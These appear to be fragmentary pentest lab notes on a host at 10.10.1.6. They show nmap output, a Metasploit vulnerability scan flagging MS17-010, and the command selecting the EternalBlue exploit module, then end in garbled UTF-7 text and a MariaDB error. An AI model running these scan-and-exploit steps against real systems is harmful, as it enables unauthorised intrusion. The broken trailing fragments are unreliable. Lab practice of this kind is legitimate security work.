nmap 10.10.1.6

```
Starting Nmap 7.92 ( https://nmap.org ) at 2022-05-13 02:08 EDT
Nmap scan report for 10.10.1.6
Host is up (0.0027s latency).
Not shown: 995 closed tcp ports (conn-refused)
PORT     STATE SERVICE
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3306/tcp open  mysql
3389/tcp open  ms-wbt-server

Nmap done: 1 IP address (1 host up) scanned in 13.49 seconds
```

Masploit

> db_nmap -v --script vuln 10.10.1.6


```
3389/tcp open  ms-wbt-server
[*] Nmap: Host script results:
[*] Nmap: |_smb-vuln-ms10-054: false
[*] Nmap: | smb-vuln-ms17-010:
[*] Nmap: |   VULNERABLE:
[*] Nmap: |   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
[*] Nmap: |     State: VULNERABLE
[*] Nmap: |     IDs:  CVE:CVE-2017-0143
[*] Nmap: |     Risk factor: HIGH
[*] Nmap: |       A critical remote code execution vulnerability exists in Microsoft SMBv1
[*] Nmap: |        servers (ms17-010).
[*] Nmap: |
[*] Nmap: |     Disclosure date: 2017-03-14
[*] Nmap: |     References:
[*] Nmap: |       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143
[*] Nmap: |       https://technet.microsoft.com/en-us/library/security/ms17-010.aspx
[*] Nmap: |_      https://blogs.technet.microsoft.com/msrc/2017/05/12/customer-guidance-for-wannacrypt-attacks/
[*] Nmap: |_samba-vuln-cve-2012-1182: NT_STATUS_ACCESS_DENIED
[*] Nmap: |_smb-vuln-ms10-061: NT_STATUS_ACCESS_DENIED
[*] Nmap: NSE: Script Post-scanning.
```

use exploit/windows/smb/ms17_010_eternalblue
s

utf-7
`D+ACYAIw-65533+ADsAJgAj-65533+ADsAJgAj-65533+ADsA/w-j+AAQ-Host '10.10.1.2' is not allowed to connect to this MariaDB server`